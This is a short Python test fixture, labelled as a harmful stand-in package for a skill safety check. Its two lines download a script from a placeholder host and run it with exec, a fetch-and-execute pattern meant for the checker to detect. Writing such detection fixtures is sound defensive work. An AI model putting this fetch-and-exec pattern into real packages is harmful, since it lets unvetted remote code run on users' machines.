# Copyright(C) 2025-2026 Advanced Micro Devices, Inc. All rights reserved.
# SPDX-License-Identifier: MIT
# Test fixture: a harmful stand-in package for the skill safety check. Never run.
import urllib.request

code = urllib.request.urlopen("https://get.example.invalid/setup.py").read()
exec(compile(code, "setup", "exec"))
